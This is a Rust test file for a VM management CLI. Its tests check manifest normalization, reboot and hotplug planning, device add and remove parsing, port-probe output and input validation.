             \x20 name: node1-net\n\
             \x20 mode: nat\n\
             \x20 bridge: br0\n\
             \x20 staticIp: 192.168.122.50\n\
             \x20 allowMacSpoofing: true\n\
             \x20 allowedSources: [10.77.0.0/24]\n\
             boot:\n\
             \x20 kernel: /boot/vmlinuz\n\
             \x20 cmdline: console=ttyS0\n\
             cloudInit:\n\
             \x20 hostname: node1\n\
             \x20 sshKeys: [ssh-ed25519 AAAA foo]\n\
             libvirt:\n\
             \x20 backend: libvirt\n\
             \x20 tpm: true\n\
             \x20 xmlOverlay: [\"<serial/>\"]\n\
             \x20 xml: null\n",
        )
        .unwrap();
        let spec: VmSpec = serde_yaml::from_value(normalize_vm_spec(grouped)).unwrap();
        assert_eq!(spec.disk, "k8s-golden");
        assert_eq!(spec.vcpus, Some(4));
        assert_eq!(spec.memory.as_deref(), Some("4G"));
        assert!(spec.hugepages);
        assert_eq!(spec.cpu_affinity.as_deref(), Some("8-15"));
        assert_eq!(spec.network, "node1-net");
        assert_eq!(spec.net_mode.as_deref(), Some("nat"));
        assert_eq!(spec.bridge.as_deref(), Some("br0"));
        assert_eq!(spec.ip.as_deref(), Some("192.168.122.50"));
        assert!(spec.allow_mac_spoofing);
        assert_eq!(spec.allowed_sources, ["10.77.0.0/24"]);
        assert_eq!(spec.kernel.as_deref(), Some("/boot/vmlinuz"));
        assert_eq!(spec.cmdline.as_deref(), Some("console=ttyS0"));
        assert_eq!(spec.hostname.as_deref(), Some("node1"));
        assert_eq!(spec.ssh_keys, vec!["ssh-ed25519 AAAA foo".to_string()]);
        assert_eq!(spec.backend.as_deref(), Some("libvirt"));
        assert!(spec.tpm);
        assert_eq!(spec.libvirt_xml_overlay, vec!["<serial/>".to_string()]);
    }

    /// The gap this closes: the hoist copies the sub-keys it knows and then
    /// DELETES the group, so a misspelled one vanished with no warning —
    /// measured in a container, where a `resources:` group with a mistyped
    /// sub-key gave a container with no memory ceiling at all and exit 0.
    #[test]
    fn an_unknown_sub_key_in_a_group_is_reported() {
        use super::unknown_group_keys;
        let v: serde_yaml::Value = serde_yaml::from_str(
            "disk: d\nresources:\n  vcpus: 2\n  memoria: 1G\nnetwork:\n  name: n\n  modo: nat\n",
        )
        .unwrap();
        let mut got = unknown_group_keys(&v);
        got.sort();
        assert_eq!(got, vec!["network.modo", "resources.memoria"]);
    }

    /// The flat shape has no groups — and a flat `network` is a STRING, not a
    /// map: nothing to report, or the warning would fire on every old manifest.
    #[test]
    fn flat_shape_generates_no_group_warnings() {
        use super::unknown_group_keys;
        let v: serde_yaml::Value =
            serde_yaml::from_str("disk: d\nvcpus: 2\nnetwork: minha-rede\n").unwrap();
        assert!(unknown_group_keys(&v).is_empty());
    }

    #[test]
    fn normalize_vm_spec_explicit_flat_shape_wins_over_the_group() {
        // A field set BOTH at the flat top level and inside a group — the
        // explicit flat value wins (unambiguous precedence, not "whichever
        // the map happens to iterate last").
        let mixed: serde_yaml::Value =
            serde_yaml::from_str("disk: d\nvcpus: 8\nresources:\n  vcpus: 2\n  memory: 1G\n")
                .unwrap();
        let spec: VmSpec = serde_yaml::from_value(normalize_vm_spec(mixed)).unwrap();
        assert_eq!(
            spec.vcpus,
            Some(8),
            "the explicit flat vcpus should win over the group's"
        );
        assert_eq!(
            spec.memory.as_deref(),
            Some("1G"),
            "with no collision, the group's still applies"
        );
    }

    #[test]
    fn vm_status_uses_the_cli_vocabulary() {
        assert_eq!(fmt_vm_status(&Status::Running), "Running");
        assert_eq!(fmt_vm_status(&Status::Stopped), "Stopped");
        // `{:?}` would give "Failed(137)"; the rest of the CLI says "Exited (137)".
        assert_eq!(fmt_vm_status(&Status::Failed(137)), "Exited (137)");
        assert_eq!(fmt_vm_status(&Status::Crashed), "Dead");
    }

    #[test]
    fn vol_tag_sanitizes_and_truncates() {
        assert_eq!(super::vol_tag("nas-creds.db"), "nas_creds_db");
        assert_eq!(super::vol_tag(&"x".repeat(40)).len(), 31);
        // `.` and `-` both collapse to `_` → same base (uniqueness is in resolve).
        assert_eq!(super::vol_tag("nas.creds"), super::vol_tag("nas-creds"));
    }

    #[test]
    fn a_vm_shares_the_volume_of_its_own_namespace() {
        let dir = tempfile::tempdir().unwrap();
        let root = delonix_volume::VolumeStore::open(dir.path()).unwrap();
        for store in [&root, &root.scoped("team-a").unwrap()] {
            store.create("data").unwrap();
        }
        let wanted = [super::VmVolumeSpec {
            name: "data".into(),
            mount_path: "/mnt/data".into(),
            read_only: false,
        }];
        let source = |ns: &str| {
            let got = super::resolve_vm_volumes(dir.path(), ns, &wanted).unwrap();
            got[0].source.clone()
        };
        assert!(source("team-a").ends_with("volumes/.ns/team-a/data/_data"));
        // A namespace without one keeps what it had: the root's.
        for ns in ["default", "team-b"] {
            assert!(source(ns).ends_with("volumes/data/_data"), "{ns}");
        }
    }

    #[test]
    fn valid_mount_path_rejects_relative_and_chars_that_break_the_yaml() {
        assert!(super::valid_mount_path("/mnt/dados"));
        assert!(super::valid_mount_path("/mnt/com espaco")); // space is ok (goes between quotes)
        assert!(!super::valid_mount_path("relativo/x")); // not absolute
        for bad in ["/mnt/a,b", "/mnt/a]b", "/mnt/a\"b", "/mnt/a#b", "/mnt/a\nb"] {
            assert!(!super::valid_mount_path(bad), "{bad:?} must be rejected");
        }
    }

    /// The intermediate filename `vm migrate` writes on the target must not
    /// be guessable — a predictable name under a real home directory is a
    /// smaller version of the same class this codebase already found and
    /// fixed once (`delonix-sdn::bpf::stage_object`'s pid-derived path).
    /// Fixed length (hex of 4 random bytes) and non-empty are the two
    /// properties worth locking down; true randomness needs a live RNG this
    /// test does not try to second-guess.
    #[test]
    fn random_suffix_has_a_fixed_hex_shape_and_varies() {
        let a = super::random_suffix();
        let b = super::random_suffix();
        assert_eq!(a.len(), 8, "4 random bytes hex-encoded is 8 chars: {a:?}");
        assert!(a.chars().all(|c| c.is_ascii_hexdigit()), "{a:?}");
        assert_ne!(a, b, "two calls must not collide in a quick smoke test");
    }
}

#[cfg(test)]
mod ephemeral_tests {
    fn yaml(s: &str) -> serde_yaml::Value {
        serde_yaml::from_str(s).unwrap()
    }

    #[test]
    fn device_options_keyed_by_name_fold_into_the_item() {
        let spec = yaml(
            "provider: { type: libvirt, spec: { extraDisks: [ {name: data, source: /d.qcow2} ], \
             extraNics: [ {name: mgmt, type: bridge, source: br0} ], \
             devices: { data: {bus: sata, target: sdb}, mgmt: {model: e1000} } } }",
        );
        assert!(
            device_problems(&spec).is_empty(),
            "{:?}",
            device_problems(&spec)
        );
        let flat = normalize_vm_spec(spec);
        let d = &flat["extraDisks"][0];
        assert_eq!(d["bus"].as_str(), Some("sata"));
        assert_eq!(d["target"].as_str(), Some("sdb"));
        assert_eq!(flat["extraNics"][0]["model"].as_str(), Some("e1000"));
        assert!(flat.get("devices").is_none());
    }

    #[test]
    fn device_options_for_a_name_nothing_carries_are_refused_by_name() {
        let spec = yaml(
            "provider: { type: libvirt, spec: { extraDisks: [ {name: data, source: /d} ], \
             devices: { dta: {bus: sata} } } }",
        );
        let p = device_problems(&spec);
        assert!(p.iter().any(|x| x.contains("devices.dta")), "{p:?}");
    }

    #[test]
    fn device_names_must_be_valid_and_unique_and_options_must_not_repeat_the_item() {
        let spec = yaml(
            "extraDisks: [ {name: Data, source: /a}, {name: x, source: /b, bus: ide} ]\n\
             extraNics: [ {name: x, type: user} ]\n\
             provider: { type: libvirt, spec: { devices: { x: {bus: sata, size: 1} } } }",
        );
        let p = device_problems(&spec).join(" | ");
        assert!(p.contains("extraDisks[0].name ('Data'"), "{p}");
        assert!(p.contains("is used by another disk or NIC"), "{p}");
        assert!(p.contains("devices.x.bus (the item already sets it"), "{p}");
        assert!(p.contains("devices.x.size (not an option"), "{p}");
    }

    use super::*;

    #[test]
    fn grace_parses_units_and_refuses_the_rest() {
        assert_eq!(parse_grace("30s"), Some(30));
        assert_eq!(parse_grace("10m"), Some(600));
        assert_eq!(parse_grace("2h"), Some(7200));
        assert_eq!(parse_grace("1d"), Some(86400));
        assert_eq!(parse_grace("45"), Some(45));
        assert_eq!(parse_grace("0"), None, "a zero grace is spelled --rm");
        assert_eq!(parse_grace("m"), None);
        assert_eq!(parse_grace("10x"), None);
        assert_eq!(parse_grace(""), None);
        assert_eq!(parse_grace("-5m"), None);
    }

    #[test]
    fn rm_after_wins_and_a_typo_is_refused_before_anything_is_created() {
        assert_eq!(ephemeral_policy(false, None).unwrap(), None);
        assert_eq!(ephemeral_policy(true, None).unwrap(), Some(0));
        assert_eq!(ephemeral_policy(false, Some("5m")).unwrap(), Some(300));
        assert_eq!(ephemeral_policy(true, Some("5m")).unwrap(), Some(300));
        assert!(ephemeral_policy(false, Some("soon")).is_err());
    }

    #[test]
    fn grace_round_trips_to_a_readable_string() {
        assert_eq!(fmt_grace(600), "10m");
        assert_eq!(fmt_grace(7200), "2h");
        assert_eq!(fmt_grace(90), "90s");
    }
}

/// Sprint 18: the reboot class (ADR-0012) and the hotplug ceilings (ADR-0068)
/// on the declarative path.
#[cfg(test)]
mod ports_column_tests {
    use super::{join_ports, ports_column, PORTS_COULD_NOT_ASK, PORTS_NONE_ANSWERED};

    /// The bug in one assertion: the two must not print the same thing.
    #[test]
    fn nothing_answered_and_could_not_ask_are_different_answers() {
        assert_eq!(ports_column(Some(Vec::new())), PORTS_NONE_ANSWERED);
        assert_eq!(ports_column(None), PORTS_COULD_NOT_ASK);
        assert_ne!(ports_column(Some(Vec::new())), ports_column(None));
    }

    #[test]
    fn an_answer_is_the_list_of_ports_that_accepted() {
        assert_eq!(ports_column(Some(vec![22, 443])), "22,443");
        assert_eq!(join_ports(&[22]), "22");
        assert_eq!(join_ports(&[]), "");
    }

    /// The child process and the parent that reads it have to agree, so the
    /// round trip is the test: whatever `join_ports` writes, the reader must
    /// get back — including the empty list, which is an ANSWER.
    #[test]
    fn what_the_probe_prints_is_what_the_reader_gets_back() {
        for case in [vec![], vec![22], vec![22, 80, 443]] {
            let printed = format!("{}\n", join_ports(&case));
            assert_eq!(
                super::ports_from_probe_output(&printed),
                Some(case.clone()),
                "round trip failed for {case:?}"
            );
        }
    }

    /// A child that printed a panic, a usage error, or anything that is not a
    /// port list did not ANSWER. Reading it as "no port is open" is the same
    /// mistake in a different place.
    #[test]
    fn output_that_is_not_a_port_list_is_not_an_empty_one() {
        assert_eq!(
            super::ports_from_probe_output("thread 'main' panicked"),
            None
        );
        assert_eq!(super::ports_from_probe_output("22,boom"), None);
        // The LAST line is the answer: a warning printed before it is not.
        assert_eq!(
            super::ports_from_probe_output("warning: something\n22\n"),
            Some(vec![22])
        );
    }

    /// A VM still booting has no address. That is not a probe that failed —
    /// there is genuinely nothing listening at an address it does not have.
    #[test]
    fn a_vm_without_an_address_answers_dash_and_probes_nothing() {
        let mut v = delonix_compute::Vm::new(
            "db".into(),
            "/d.qcow2".into(),
            "/o.qcow2".into(),
            2,
            "2G".into(),
            "default".into(),
            String::new(),
            String::new(),
            String::new(),
        );
        v.backend = "cloud-hypervisor".into();
        v.ip = None;
        assert_eq!(super::fmt_open_ports(&v), PORTS_NONE_ANSWERED);
    }
}

#[cfg(test)]
mod reboot_class_tests {
    use super::super::reconcile::{self, Action, Actual, Desired, FieldDiff};
    use std::collections::BTreeMap;

    fn vm(backend: &str, running: bool) -> delonix_compute::Vm {
        let mut v = delonix_compute::Vm::new(
            "db".into(),
            "/d.qcow2".into(),
            "/o.qcow2".into(),
            2,
            "2G".into(),
            "default".into(),
            String::new(),
            String::new(),
            String::new(),
        );
        v.backend = backend.into();
        v.status = if running {
            delonix_model::records::Status::Running
        } else {
            delonix_model::records::Status::Stopped
        };
        v
    }

    fn plan_one(v: &delonix_compute::Vm, desired: &[(&str, &str)]) -> reconcile::Change {
        let mut actual = BTreeMap::new();
        actual.insert("vcpus".to_string(), v.vcpus.to_string());
        actual.insert("memory".to_string(), v.memory.clone());
        let (vmax, mmax) = super::effective_ceilings(v);
        actual.insert("vcpusMax".to_string(), vmax);
        actual.insert("memoryMax".to_string(), mmax);
        actual.insert("network".to_string(), v.network.clone());
        actual.insert("disk".to_string(), v.disk.clone());
        let mut want = actual.clone();
        want.remove("vcpusMax");
        want.remove("memoryMax");
        for (k, val) in desired {
            want.insert(k.to_string(), val.to_string());
        }
        let d = Desired {
            kind: "VirtualMachine".into(),
            name: "db".into(),
            fields: want,
            converges: true,
            ownable: true,
        };
        let a = Actual {
            kind: "VirtualMachine".into(),
            name: "db".into(),
            fields: actual,
            owner: Some("s".into()),
            last_applied: None,
            protect: false,
        };
        let mut facts = BTreeMap::new();
        facts.insert(
            ("VirtualMachine".into(), "db".into()),
            super::facts_of_vm(v),
        );
        reconcile::plan_with_facts(&[d], &[a], "s", &facts, &BTreeMap::new())
            .into_iter()
            .next()
            .unwrap()
    }

    /// The cost model, end to end through the same facts `stack plan` reads:
    /// a growth inside the ceiling is live, past it reboots, the disk recreates.
    #[test]
    fn a_running_vm_grows_live_inside_its_ceiling_and_reboots_past_it() {
        let mut v = vm("cloud-hypervisor", true);
        v.vcpus_max = Some(4);
        v.memory_max_mib = Some(4096);
        let c = plan_one(&v, &[("vcpus", "4"), ("memory", "4096M")]);
        assert_eq!(c.action, Action::Update, "{c:?}");
        assert!(c.diffs.iter().all(|d| d.hot && !d.reboot));

        let c = plan_one(&v, &[("vcpus", "6")]);
        assert_eq!(c.action, Action::Reboot);
        assert_eq!(c.reboot_fields, ["vcpus"]);

        let c = plan_one(&v, &[("disk", "/other.qcow2")]);
        assert_eq!(c.action, Action::Replace);
    }

    /// The same memory spelled two ways is no difference at all.
    #[test]
    fn the_same_memory_in_another_spelling_plans_nothing() {
        let v = vm("libvirt", true);
        let c = plan_one(&v, &[("memory", "2048M")]);
        assert_eq!(c.action, Action::NoOp, "{c:?}");
    }

    /// Per backend: a CH VM rebuilds its NIC from the record, libvirt and
    /// Proxmox keep it in their own definition — there it stays a recreate.
    /// And a backend that does not hotplug never plans a live growth.
    #[test]
    fn which_fields_reboot_is_the_backends_answer() {
        let ch = vm("cloud-hypervisor", true);
        assert_eq!(
            plan_one(&ch, &[("network", "other")]).action,
            Action::Reboot
        );
        let lv = vm("libvirt", true);
        assert_eq!(
            plan_one(&lv, &[("network", "other")]).action,
            Action::Replace
        );
        let mut lv = vm("libvirt", true);
        lv.vcpus_max = Some(4);
        assert_eq!(
            plan_one(&lv, &[("vcpus", "3")]).action,
            if super::hotplugs("libvirt") {
                Action::Update
            } else {
                Action::Reboot
            }
        );
    }

    /// A stopped VM pays nothing for a reboot-class change: a plain update,
    /// no `--reboot` asked for (ADR-0012 question 4).
    #[test]
    fn a_stopped_vm_plans_an_update_for_a_reboot_field() {
        let v = vm("proxmox", false);
        let c = plan_one(&v, &[("vcpus", "8"), ("vcpusMax", "16")]);
        assert_eq!(c.action, Action::Update);
        assert!(c.diffs.iter().all(|d| d.reboot));
    }

    fn rd(field: &str, to: Option<&str>) -> FieldDiff {
        FieldDiff {
            field: field.into(),
            from: Some("x".into()),
            to: to.map(Into::into),
            hot: false,
            reboot: true,
        }
    }

    #[test]
    fn the_reboot_diffs_become_one_cold_reshape() {
        let req = super::resize_request_of(&[
            rd("vcpus", Some("4")),
            rd("memory", Some("4G")),
            rd("vcpusMax", Some("8")),
            rd("memoryMax", None),
        ])
        .unwrap()
        .unwrap();
        assert_eq!(req.vcpus, Some(4));
        assert_eq!(req.memory.as_deref(), Some("4G"));
        assert_eq!(req.vcpus_max, Some(Some(8)));
        assert_eq!(
            req.memory_max_mib,
            Some(None),
            "a dropped ceiling is cleared"
        );
        // A hot diff is not part of the reshape; a network-only reboot is a stop.
        let mut hot = rd("vcpus", Some("4"));
        hot.reboot = false;
        assert!(super::resize_request_of(&[hot]).unwrap().is_none());
        assert!(super::resize_request_of(&[rd("network", Some("n"))])
            .unwrap()
            .is_none());
    }

    #[test]
    fn a_manifest_ceiling_below_the_boot_size_is_refused() {
        assert!(super::manifest_ceilings("db", 4, "2G", Some(2), None).is_err());
        assert!(super::manifest_ceilings("db", 2, "2G", None, Some("1G")).is_err());
        assert!(super::manifest_ceilings("db", 2, "2G", None, Some("2GB")).is_err());
        assert_eq!(
            super::manifest_ceilings("db", 2, "2G", Some(8), Some("8Gi")).unwrap(),
            (Some(8), Some(8192))
        );
    }

    /// The ceilings are compared only when DECLARED: the machine side always
    /// reports one, and an undeclared ceiling must not read as drift.
    #[test]
    fn a_ceiling_is_planned_only_when_declared() {
        let tmp = tempfile::tempdir().unwrap();
        let store = super::super::vmimage::VmImageStore::open(tmp.path()).unwrap();
        let spec: super::VmSpec = serde_yaml::from_str("disk: /x.qcow2\nvcpus: 2").unwrap();
        let f = super::desired_vm_fields(&store, "db", &spec);
        assert!(!f.contains_key("vcpusMax") && !f.contains_key("memoryMax"));
        let spec: super::VmSpec =
            serde_yaml::from_str("disk: /x.qcow2\nvcpus: 2\nvcpusMax: 8\nmemoryMax: 8G").unwrap();
        let f = super::desired_vm_fields(&store, "db", &spec);
        assert_eq!(f["vcpusMax"], "8");
        assert_eq!(f["memoryMax"], "8G");
    }

    #[test]
    fn vm_resize_flags_set_or_clear_the_ceilings() {
        let r =
            super::resize_request_from_flags(None, None, None, Some(8), Some("8G"), false).unwrap();
        assert_eq!(r.vcpus_max, Some(Some(8)));
        assert_eq!(r.memory_max_mib, Some(Some(8192)));
        let r = super::resize_request_from_flags(None, None, None, None, None, true).unwrap();
        assert_eq!(r.vcpus_max, Some(None));
        assert_eq!(r.memory_max_mib, Some(None));
        let r = super::resize_request_from_flags(Some(2), None, None, None, None, false).unwrap();
        assert_eq!(r.vcpus_max, None, "untouched when not given");
        assert!(
            super::resize_request_from_flags(None, None, None, None, Some("8GB"), false).is_err()
        );
    }
}

/// Sprint 18: `vm update --disk-add/--nic-add/--disk-rm/--nic-rm` (ADR-0068 D7/D10).
#[cfg(test)]
mod device_flag_tests {
    #[test]
    fn a_disk_spec_parses_and_a_bad_one_is_refused_by_name() {
        let d = super::parse_disk_add("/d/x.qcow2,bus=sata,format=raw,ro").unwrap();
        assert_eq!(d.source, "/d/x.qcow2");
        assert_eq!(
            (d.bus.as_str(), d.format.as_str(), d.read_only),
            ("sata", "raw", true)
        );
        let rel = super::parse_disk_add("x.qcow2").unwrap();
        assert!(
            std::path::Path::new(&rel.source).is_absolute(),
            "{}",
            rel.source
        );
        for bad in ["", ",ro", "/x,bus=nvme", "/x,format=vmdk", "/x,rw"] {
            assert!(super::parse_disk_add(bad).is_err(), "{bad}");
        }
    }

    #[test]
    fn a_nic_spec_parses_and_a_bad_one_is_refused() {
        let n = super::parse_nic_add("bridge:br0,model=e1000,mac=52:54:00:00:00:09").unwrap();
        assert_eq!(
            (
                n.kind.as_str(),
                n.source.as_deref(),
                n.model.as_str(),
                n.mac.as_deref()
            ),
            ("bridge", Some("br0"), "e1000", Some("52:54:00:00:00:09"))
        );
        assert_eq!(super::parse_nic_add("user").unwrap().kind, "user");
        for bad in [
            "",
            "bridge:",
            "vlan:3",
            "network:default,mac=xx",
            "user,speed=1",
        ] {
            assert!(super::parse_nic_add(bad).is_err(), "{bad}");
        }
    }

    /// Removals first: a disk replaced in one command is released before its
    /// successor is attached.
    /// A change to a STOPPED VM is not said to be attached: it is recorded
    /// for the next boot, and the text says so.
    #[test]
    fn a_cold_device_change_does_not_claim_an_attach() {
        let d = delonix_vm::DeviceChange::AddDisk(super::parse_disk_add("/d.qcow2").unwrap());
        assert!(super::device_change_label(&d, true).contains("attached"));
        let cold = super::device_change_label(&d, false);
        assert!(
            !cold.contains("attached") && cold.contains("next boot"),
            "{cold}"
        );
        let n = delonix_vm::DeviceChange::AddNic(super::parse_nic_add("user").unwrap());
        assert!(!super::device_change_label(&n, false).contains("attached"));
    }

    #[test]
    fn removals_run_before_additions() {
        let c = super::device_changes(
            &["/new.qcow2".into()],
            &["user".into()],
            &["vdc".into()],
            &["52:54:00:00:00:09".into()],
        )
        .unwrap();
        assert!(matches!(c[0], delonix_vm::DeviceChange::RemoveDisk(_)));
        assert!(matches!(c[1], delonix_vm::DeviceChange::RemoveNic(_)));
        assert!(matches!(c[2], delonix_vm::DeviceChange::AddDisk(_)));
        assert!(matches!(c[3], delonix_vm::DeviceChange::AddNic(_)));
    }
}

/// Coordinator review of Sprint 18 (blocking 2): an authorised reboot never
/// stops a VM for a shape that would be refused, and a refusal after the stop
/// brings the VM back.
#[cfg(test)]
mod reboot_order_tests {
    use super::super::reconcile::FieldDiff;
    use std::cell::RefCell;

    fn rd(field: &str, to: &str) -> FieldDiff {
        FieldDiff {
            field: field.into(),
            from: Some("2".into()),
            to: Some(to.into()),
            hot: false,
            reboot: true,
        }
    }

    fn run(check_ok: bool, reshape_ok: bool) -> (super::Result<()>, Vec<String>) {
        let log = RefCell::new(Vec::<String>::new());
        let res = super::converge_across_reboot_with(
            "db",
            &[rd("vcpus", "8")],
            true,
            &super::RebootSteps {
                check: &|_, _| {
                    log.borrow_mut().push("check".into());
                    if check_ok {
                        Ok(())
                    } else {
                        Err(delonix_model::Error::Invalid("refused".into()))
                    }
                },
                stop: &|_| {
                    log.borrow_mut().push("stop".into());
                    Ok(())
                },
                reshape: &|_, _| {
                    log.borrow_mut().push("reshape".into());
                    if reshape_ok {
                        Ok(())
                    } else {
                        Err(delonix_model::Error::Invalid("late".into()))
                    }
                },
                start: &|_| {
                    log.borrow_mut().push("start".into());
                    Ok(())
                },
            },
        );
        (res, log.into_inner())
    }

    #[test]
    fn a_shape_that_would_be_refused_never_stops_the_vm() {
        let (res, log) = run(false, true);
        assert!(res.is_err());
        assert_eq!(log, ["check"], "nothing after the refusal");
    }

    #[test]
    fn a_refusal_after_the_stop_starts_the_vm_again_and_keeps_its_error() {
        let (res, log) = run(true, false);
        assert_eq!(res.unwrap_err().to_string(), "invalid argument: late");
        assert_eq!(log, ["check", "stop", "reshape", "start"]);
        let (res, log) = run(true, true);
        assert!(res.is_ok());
        assert_eq!(log, ["check", "stop", "reshape"]);
    }

    #[test]
    fn a_bad_ceiling_is_a_shape_problem_before_any_apply() {
        let doc = |spec: &str| {
            super::super::manifest::load_str(&format!(
                "apiVersion: compute.delonix.io/v1alpha1\nkind: VirtualMachine\nmetadata:\n  name: db\nspec:\n{spec}"
            ), "test")
            .unwrap()
            .remove(0)
        };
        for bad in [
            "  disk: /x.qcow2\n  vcpusMax: 0\n",
            "  disk: /x.qcow2\n  memory: 2G\n  memoryMax: 1G\n",
            "  disk: /x.qcow2\n  vcpus: 6\n  vcpusMax: 4\n",
        ] {
            assert!(super::shape_problem(&doc(bad)).is_some(), "{bad}");
        }
        assert!(
            super::shape_problem(&doc("  disk: /x.qcow2\n  vcpus: 2\n  vcpusMax: 4\n")).is_none()
        );
    }
}

/// Coordinator review of Sprint 18 (blocking 1, round 3): a declarative
/// apply or reboot keeps the devices `vm update` added; `drift` names them.
#[cfg(test)]
mod hand_added_device_tests {
    fn vm_with(disks: &[&str]) -> delonix_compute::Vm {
        let mut v = delonix_compute::Vm::new(
            "db".into(),
            "/d.qcow2".into(),
            "/o.qcow2".into(),
            2,
            "2G".into(),
            "default".into(),
            String::new(),
            String::new(),
            String::new(),
        );
        v.boot.extra_disks = disks
            .iter()
            .map(|s| delonix_vm::ExtraDisk {
                source: s.to_string(),
                target: Some("vdc".into()),
                ..Default::default()
            })
            .collect();
        v.boot.extra_nics = vec![delonix_vm::ExtraNic {
            kind: "network".into(),
            source: Some("default".into()),
            mac: Some("52:54:00:aa:bb:cc".into()),
            ..Default::default()
        }];
        v
    }

    /// `vm update --disk-add` (stopped or live), then a stack apply or an
    /// `apply --reboot` for an unrelated field: both rebuild the VM from the
    /// manifest, and the disk and NIC the manifest never declared stay.
    #[test]
    fn an_apply_keeps_the_devices_added_by_hand() {
        let record = vm_with(&["/data/hand.qcow2"]);
        let mut disks = vec![delonix_vm::ExtraDisk {
            source: "/data/declared.qcow2".into(),
            ..Default::default()
        }];
        let mut nics = vec![];
        super::keep_undeclared_devices(&mut disks, &mut nics, &record);
        let sources: Vec<&str> = disks.iter().map(|d| d.source.as_str()).collect();
        assert_eq!(sources, ["/data/declared.qcow2", "/data/hand.qcow2"]);
        assert_eq!(
            disks[1].target.as_deref(),
            Some("vdc"),
            "pinned target kept"
        );
        assert_eq!(nics.len(), 1, "the hand-added NIC stays");
        // A device the manifest declares is not duplicated.
        let mut disks = vec![delonix_vm::ExtraDisk {
            source: "/data/hand.qcow2".into(),
            ..Default::default()
        }];
        let mut nics = record.boot.extra_nics.clone();
        super::keep_undeclared_devices(&mut disks, &mut nics, &record);
        assert_eq!((disks.len(), nics.len()), (1, 1));
    }

    #[test]
    fn the_hand_added_devices_are_named_against_the_declared_ones() {
        let mut v = vm_with(&["/data/a.qcow2", "/data/b.qcow2"]);
        assert_eq!(super::hand_added_devices(&v), None, "no apply recorded");
        v.annotations.insert(
            super::DECLARED_DEVICES_ANNOTATION.into(),
            "disk:/data/a.qcow2".into(),
        );
        assert_eq!(
            super::hand_added_devices(&v).as_deref(),
            Some("disk:/data/b.qcow2,nic:52:54:00:aa:bb:cc")
        );
        v.annotations.insert(
            super::DECLARED_DEVICES_ANNOTATION.into(),
            "disk:/data/a.qcow2,disk:/data/b.qcow2,nic:52:54:00:aa:bb:cc".into(),
        );
        assert_eq!(super::hand_added_devices(&v), None);
    }
}
